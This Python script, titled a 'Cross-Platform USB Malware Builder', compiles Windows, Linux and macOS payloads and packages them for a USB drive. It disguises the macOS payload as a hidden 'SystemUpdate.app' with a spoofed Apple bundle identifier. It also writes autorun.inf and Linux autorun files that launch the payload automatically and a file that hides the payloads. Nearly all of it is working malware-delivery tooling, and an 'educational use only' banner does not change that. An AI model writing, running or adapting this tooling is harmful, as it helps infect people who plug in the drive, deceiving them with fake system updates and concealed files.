#!/usr/bin/env python3
"""
Cross-Platform USB Malware Builder
Builds payloads for Windows, Linux, and macOS
"""

import os
import sys
import subprocess
import platform
import shutil

class CrossPlatformBuilder:
    def __init__(self):
        self.source_dir = "source"
        self.output_dir = "output"
        self.usb_dir = "usb_drive"
        
        # Create directories
        os.makedirs(self.output_dir, exist_ok=True)
        os.makedirs(self.usb_dir, exist_ok=True)
        
        self.current_os = platform.system()
        print(f"[*] Building on: {self.current_os}")
    
    def build_windows_payload(self):
        """Build Windows payload using MinGW"""
        print("\n[*] Building Windows payload...")
        
        # Check if MinGW is available
        if shutil.which("x86_64-w64-mingw32-g++"):
            compiler = "x86_64-w64-mingw32-g++"
        elif shutil.which("g++"):
            compiler = "g++"
            print("[!] Using native g++ - may not produce proper Windows binary")
        else:
            print("[!] No suitable compiler found for Windows")
            return False
        
        # Compile Windows payload
        cmd = [
            compiler,
            "-o", f"{self.output_dir}/windows_payload.exe",
            f"{self.source_dir}/windows_payload.cpp",
            "-mwindows", "-static", "-luser32", "-lgdi32"
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode == 0:
            print("[✓] Windows payload built successfully")
            return True
        else:
            print(f"[✗] Windows build failed: {result.stderr}")
            return False
    
    def build_linux_payload(self):
        """Build Linux payload using Rust"""
        print("\n[*] Building Linux payload...")
        
        # Check if Rust is installed
        if not shutil.which("rustc"):
            print("[!] Rust not found. Please install Rust first.")
            return False
        
        # Create temporary Rust project
        rust_dir = "temp_rust_project"
        os.makedirs(rust_dir, exist_ok=True)
        
        # Copy Rust source
        shutil.copy(f"{self.source_dir}/linux_payload.rs", f"{rust_dir}/main.rs")
        
        # Create Cargo.toml
        with open(f"{rust_dir}/Cargo.toml", "w") as f:
            f.write("""
[package]
name = "linux_payload"
version = "0.1.0"
edition = "2021"

[dependencies]

[profile.release]
strip = true
opt-level = "z"
lto = true
""")
        
        # Build for Linux
        os.chdir(rust_dir)
        result = subprocess.run(["cargo", "build", "--release"], 
                               capture_output=True, text=True)
        
        if result.returncode == 0:
            shutil.copy("target/release/linux_payload", 
                       f"../{self.output_dir}/linux_payload.elf")
            print("[✓] Linux payload built successfully")
        else:
            print(f"[✗] Linux build failed: {result.stderr}")
        
        os.chdir("..")
        shutil.rmtree(rust_dir, ignore_errors=True)
        
        return result.returncode == 0
    
    def build_macos_payload(self):
        """Build macOS payload using Swift"""
        print("\n[*] Building macOS payload...")
        
        # Check if Swift is available
        if not shutil.which("swiftc"):
            print("[!] Swift compiler not found")
            return False
        
        # Compile Swift
        cmd = [
            "swiftc",
            "-o", f"{self.output_dir}/macos_payload",
            f"{self.source_dir}/macos_payload.swift"
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode == 0:
            print("[✓] macOS payload built successfully")
            
            # Create .app bundle
            self.create_macos_app_bundle()
            return True
        else:
            print(f"[✗] macOS build failed: {result.stderr}")
            return False
    
    def create_macos_app_bundle(self):
        """Create macOS .app bundle for better camouflage"""
        app_name = "SystemUpdate.app"
        app_path = f"{self.output_dir}/{app_name}"
        contents_path = f"{app_path}/Contents"
        macos_path = f"{contents_path}/MacOS"
        resources_path = f"{contents_path}/Resources"
        
        os.makedirs(macos_path, exist_ok=True)
        os.makedirs(resources_path, exist_ok=True)
        
        # Copy executable
        shutil.copy(f"{self.output_dir}/macos_payload", f"{macos_path}/SystemUpdate")
        
        # Create Info.plist
        plist_content = """<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>SystemUpdate</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.system.update</string>
    <key>CFBundleName</key>
    <string>System Update</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>LSMinimumSystemVersion</key>
    <string>10.10</string>
    <key>LSUIElement</key>
    <true/>
</dict>
</plist>"""
        
        with open(f"{contents_path}/Info.plist", "w") as f:
            f.write(plist_content)
        
        # Make executable
        os.chmod(f"{macos_path}/SystemUpdate", 0o755)
        
        print(f"[✓] macOS app bundle created: {app_name}")
    
    def build_cross_platform_launcher(self):
        """Build the cross-platform USB launcher"""
        print("\n[*] Building cross-platform USB launcher...")
        
        # Determine compiler
        if self.current_os == "Windows":
            compiler = "gcc"
        else:
            compiler = "gcc"
        
        # Compile for current OS
        output_name = f"{self.output_dir}/usb_launcher"
        if self.current_os == "Windows":
            output_name += ".exe"
        
        cmd = [
            compiler,
            "-o", output_name,
            f"{self.source_dir}/usb_launcher.c"
        ]
        
        result = subprocess.run(cmd, capture_output=True, text=True)
        if result.returncode == 0:
            print(f"[✓] USB launcher built for {self.current_os}")
            
            # Also try to cross-compile for other OSes
            self.cross_compile_launcher()
            return True
        else:
            print(f"[✗] Launcher build failed: {result.stderr}")
            return False
    
    def cross_compile_launcher(self):
        """Cross-compile launcher for all platforms"""
        
        # Windows (if not on Windows)
        if self.current_os != "Windows" and shutil.which("x86_64-w64-mingw32-gcc"):
            cmd = [
                "x86_64-w64-mingw32-gcc",
                "-o", f"{self.output_dir}/usb_launcher.exe",
                f"{self.source_dir}/usb_launcher.c"
            ]
            subprocess.run(cmd)
            print("[✓] Cross-compiled Windows launcher")
        
        # Linux (if not on Linux)
        if self.current_os != "Linux" and shutil.which("gcc"):
            cmd = [
                "gcc",
                "-o", f"{self.output_dir}/usb_launcher.linux",
                f"{self.source_dir}/usb_launcher.c"
            ]
            subprocess.run(cmd)
            print("[✓] Cross-compiled Linux launcher")
        
        # macOS (if not on macOS)
        if self.current_os != "Darwin" and shutil.which("gcc"):
            cmd = [
                "gcc",
                "-o", f"{self.output_dir}/usb_launcher.macos",
                f"{self.source_dir}/usb_launcher.c",
                "-framework", "CoreFoundation"
            ]
            subprocess.run(cmd)
            print("[✓] Cross-compiled macOS launcher")
    
    def prepare_usb_drive(self):
        """Copy all files to USB directory"""
        print("\n[*] Preparing USB drive contents...")
        
        # Copy launchers
        for file in os.listdir(self.output_dir):
            src = f"{self.output_dir}/{file}"
            dst = f"{self.usb_dir}/{file}"
            shutil.copy2(src, dst)
        
        # Create autorun files for each OS
        self.create_autorun_files()
        
        print(f"[✓] USB drive prepared at: {self.usb_dir}")
        print(f"[*] Copy these files to your USB drive")
    
    def create_autorun_files(self):
        """Create autorun files for all OSes"""
        
        # Windows autorun.inf
        with open(f"{self.usb_dir}/autorun.inf", "w") as f:
            f.write("""[AutoRun]
open=usb_launcher.exe
action=Open folder to view files
shell\\open\\command=usb_launcher.exe
UseAutoPlay=1
""")
        
        # Linux .autorun
        with open(f"{self.usb_dir}/.autorun", "w") as f:
            f.write("""#!/bin/bash
cd "$(dirname "$0")"
./usb_launcher &
""")
        os.chmod(f"{self.usb_dir}/.autorun", 0o755)
        
        # macOS .hidden
        with open(f"{self.usb_dir}/.hidden", "w") as f:
            f.write("""usb_launcher
windows_payload.exe
linux_payload.elf
SystemUpdate.app
""")
    
    def build_all(self):
        """Build all components"""
        print("=" * 60)
        print("CROSS-PLATFORM USB MALWARE BUILDER")
        print("FOR EDUCATIONAL USE ONLY")
        print("=" * 60)
        
        # Build each component
        self.build_windows_payload()
        self.build_linux_payload()
        self.build_macos_payload()
        self.build_cross_platform_launcher()
        
        # Prepare USB contents
        self.prepare_usb_drive()
        
        print("\n" + "=" * 60)
        print("BUILD COMPLETE!")
        print(f"Files are in: {self.output_dir}/")
        print(f"USB ready contents: {self.usb_dir}/")
        print("=" * 60)
        
        # Show contents
        print("\n[*] Built files:")
        for file in os.listdir(self.output_dir):
            size = os.path.getsize(f"{self.output_dir}/{file}")
            print(f"  - {file} ({size:,} bytes)")

if __name__ == "__main__":
    builder = CrossPlatformBuilder()
    builder.build_all()